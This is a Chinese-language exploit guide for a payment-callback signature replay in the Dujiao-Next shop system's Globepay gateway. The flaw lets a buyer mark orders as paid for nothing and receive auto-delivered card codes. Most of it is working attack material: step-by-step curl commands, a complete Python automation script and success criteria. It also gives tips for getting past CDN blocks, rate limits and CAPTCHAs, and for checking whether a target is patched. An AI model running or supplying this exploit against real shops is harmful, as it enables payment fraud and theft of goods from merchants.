# Dujiao-Next —— Globepay 异步回调签名重放：零元置 PAID + 自动发卡

## 1. 原理（为什么不需要商户 key）

Dujiao-Next 的 Globepay 网关验签（`internal/modules/payment/infrastructure/gateway/globepay/globepay.go`）等价于：

```go
// raw = fmt.Sprintf("%s&%d&%s&%s", partnerCode, timestamp, nonceStr, credentialCode)
// sign = hex(sha256(raw))
func (g *Globepay) VerifyCallback(cfg Config, data map[string]any) bool {
    ts    := data["time"]        // 请求方自带
    nonce := data["nonce_str"]   // 请求方自带
    want  := generateSign(cfg.PartnerCode, ts, nonce, cfg.CredentialCode)
    return hmac.Equal([]byte(want), []byte(data["sign"]))
}
```

三个致命点：

1. **签名串不含订单号、不含金额、不含币种** —— 同一组 (time, nonce_str, sign) 对任意 `partner_order_id` 都成立，跨订单可复用。
2. **无时间窗**：`time` 只参与拼串，不校验是否过期。
3. **无 nonce 去重**：同一 nonce 无限次通过，天然可重放。
4. 站点把**合法签名直接发给买家**：`POST /api/v1/guest/payments` 响应里的 `data.pay_url` 的 query 就带 `time=&nonce_str=&sign=`（由真实商户凭据生成）。

所以：**拿到自己任意一笔 globepay 支付的 pay_url = 拿到对该站所有订单的「支付成功」通行证**。

## 2. 前置条件

- 目标为 Dujiao-Next，且启用了 Globepay 渠道（在 `/api/v1/public/config` 的 `payment_channels` 里找 `provider`/`type` 为 `globepay` 的那条，记 `channel_id`）。
- 商品 `purchase_type=guest`（游客可下单）或自备账号；`GET /api/v1/public/products` 可看 `purchase_type` 与 `auto_stock_available`。
- 开了 Turnstile 时需一个前端渲染出来的 `turnstile_token`（xvfb + Playwright 取）。
- **不需要**商户 key、不需要链上 txid、不需要真实支付。

注意框架特性：所有响应 HTTP 恒 200，真实语义码在 `body.status_code`（0=成功）。别按 HTTP 状态判定。

## 3. 四步复现（curl 版）

```bash
BASE=https://<shop-host>
TS=$(date +%s)

# ① 建单（游客，零成本；如需验证码带 captcha_payload）
curl -sk --noproxy '*' -X POST "$BASE/api/v1/guest/orders" \
  -H 'Content-Type: application/json' \
  -d '{"email":"zzqg'"$TS"'@example.com","order_password":"Zzq!Guest'"$TS"'x",
       "items":[{"product_id":3,"sku_id":3,"quantity":1}],
       "captcha_payload":{"turnstile_token":"<Turnstile token>"}}'
# → {"status_code":0,"data":{"order_no":"DJ2026...981393","status":"pending_payment","total_amount":"5.00"}}

# ② 建 globepay 支付，拿 pay_url（签名就在里面）
AUTH="Guest $(printf '%s\n%s' 'zzqg'"$TS"'@example.com' 'Zzq!Guest'"$TS"'x' | base64 -w0 | tr '+/' '-_' | tr -d '=')"
curl -sk --noproxy '*' -X POST "$BASE/api/v1/guest/payments" \
  -H 'Content-Type: application/json' -H "Authorization: $AUTH" \
  -d '{"order_no":"DJ2026...981393","channel_id":2}'
# → data.pay_url = https://pay.globepay.co/api/v1.0/alipay_plus/partners/<PARTNER>/orders/DJP2026...698099/web_pay
#                  ?time=1794542108603&nonce_str=5caD...&sign=4957bfe6...e2d14

# ③ 原样回放三元组（time/nonce_str/sign 一字不改；订单号用 pay_url 里的 DJP 号）
curl -sk --noproxy '*' -X POST "$BASE/api/v1/payments/callback" \
  -H 'Content-Type: application/json' \
  -d '{"partner_order_id":"DJP2026...698099","order_id":"DJP2026...698099",
       "real_fee":"57","currency":"GBP",
       "time":"1794542108603","nonce_str":"5caD...","sign":"4957bfe6...e2d14"}'
# → HTTP 200，body 原文：SUCCESS

# ④ 查单验收（金额 0 实付，状态已变 completed，凭证已发）
curl -sk --noproxy '*' "$BASE/api/v1/guest/orders/DJ2026...981393" -H "Authorization: $AUTH"
# → status=completed, paid_at=..., children[0].fulfillment={"type":"auto","status":"delivered","payload":"<真实兑换凭证>"}
```

`real_fee` / `currency` 不在签名内，随便填（示例 57 = 0.57 GBP，与原单 5.00 CNY 不符也照样通过）。

## 4. 自动化脚本

```python
#!/usr/bin/env python3
# globepay_callback_replay.py —— 仅用于自有/授权站点验证
import argparse, base64, json, re, sys, time
import urllib.request as u

def req(method, url, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    r = u.Request(url, data=data, method=method,
                  headers={"Content-Type": "application/json", **(headers or {})})
    with u.urlopen(r, timeout=25) as resp:
        raw = resp.read().decode("utf-8", "replace")
    try:
        return resp.status, json.loads(raw)
    except Exception:
        return resp.status, raw

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--base", required=True)               # https://<shop-host>
    p.add_argument("--product-id", type=int, required=True)
    p.add_argument("--sku-id", type=int, required=True)
    p.add_argument("--channel-id", type=int, default=2)
    p.add_argument("--email", default=f"zzqg{int(time.time())}@example.com")
    p.add_argument("--order-password", default="Zzq!Guest1234")
    p.add_argument("--captcha", default="")
    a = p.parse_args()
    b = a.base.rstrip("/")

    # ① 建单
    body = {"email": a.email, "order_password": a.order_password,
            "items": [{"product_id": a.product_id, "sku_id": a.sku_id, "quantity": 1}]}
    if a.captcha:
        body["captcha_payload"] = {"turnstile_token": a.captcha}
    _, r1 = req("POST", f"{b}/api/v1/guest/orders", body)
    order_no = r1["data"]["order_no"]
    print("[1] order", order_no, r1["data"]["status"])

    # ② 建支付拿 pay_url
    auth = "Guest " + base64.urlsafe_b64encode(
        f"{a.email}\n{a.order_password}".encode()).decode().rstrip("=")
    _, r2 = req("POST", f"{b}/api/v1/guest/payments",
                {"order_no": order_no, "channel_id": a.channel_id},
                {"Authorization": auth})
    pay_url = r2["data"]["pay_url"]
    print("[2] pay_url", pay_url[:120], "...")

    q = dict(re.findall(r"[?&]([^=&]+)=([^&]*)", pay_url))
    ts, nonce, sign = q["time"], q["nonce_str"], q["sign"]
    gpid = pay_url.rstrip("/").split("/orders/")[1].split("/")[0]
    print("[2] triple", ts, nonce[:12], sign[:16], "gpid", gpid)

    # ③ 原样回放（订单号用 DJP 号）
    cb = {"partner_order_id": gpid, "order_id": gpid,
          "real_fee": "0", "currency": "GBP",
          "time": ts, "nonce_str": nonce, "sign": sign}
    s3, r3 = req("POST", f"{b}/api/v1/payments/callback", cb)
    print("[3] callback", s3, repr(r3)[:120])

    # ④ 验收
    for i in range(6):
        _, r4 = req("GET", f"{b}/api/v1/guest/orders/{order_no}", headers={"Authorization": auth})
        d = r4["data"]
        print("[4]", d.get("status"), d.get("paid_at"))
        ch = (d.get("children") or [{}])[0]
        if ch.get("fulfillment"):
            print("[4] fulfillment", json.dumps(ch["fulfillment"], ensure_ascii=False))
            break
        time.sleep(2)

if __name__ == "__main__":
    main()
```

## 5. 判据（四条全中才算成立）

1. `POST /api/v1/payments/callback` 返回 HTTP 200 且 body 原文为 `SUCCESS`（不是 `{"status_code":...}` 包装）。
2. `GET /api/v1/guest/orders/<order_no>` → `status=completed`，`paid_at` 被写入。
3. `children[].fulfillment.status=delivered`，`payload` 是可用的真实卡密/兑换链接。
4. 全程无任何真实支付动作（无链上转账、无网关跳转）。

加分判据（证明「不绑定订单」）：把同一组 `time/nonce_str/sign` 拿去打**另一个新建订单**的 `partner_order_id`，同样 `SUCCESS` 并置 PAID —— 一次取证可无限复用。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| 404 或 SPA 首页 | 路径不是 `/api/v1/payments/callback`；从前端 `assets/payments-*.js` 或 `/api/v1/public/config` 确认前缀与路由 |
| `{"status_code":404,...}` | 该渠道不是 globepay，或该渠道走银行卡/表单跳转、pay_url 无 `time/nonce_str/sign` |
| 验签失败 / 订单不动 | `time`、`nonce_str`、`sign` 不是取自同一条 pay_url；必须整组原样搬 |
| 验签过了但订单仍 pending | `partner_order_id` 用错了：要用 pay_url 里的 `DJP...` 网关订单号，不是站点 `DJ...` order_no |
| 回调返回非 200 | 部分地区 CDN 拦截：`--resolve` 钉源站 IP + `--noproxy '*'` 直连 |
| 建单 429/400 | 游客下单开启 Turnstile 或限流：需要 `captcha_payload.turnstile_token`；换出口 IP |

## 7. 修复侧特征（判断目标是否已修）

上游后续在回调侧加了：签名串纳入订单号与金额、`time` 时间窗校验、`nonce_str` 去重/持久化、常量时间比较并拒绝空密钥。打之前可先看 `app_version`（`GET /api/v1/public/config` 的 `data.app_version`）与上游 release 对齐；若签名校验一改，本条立即失效——所以先做步骤②，确认 pay_url 里仍带 `sign=` 再投入。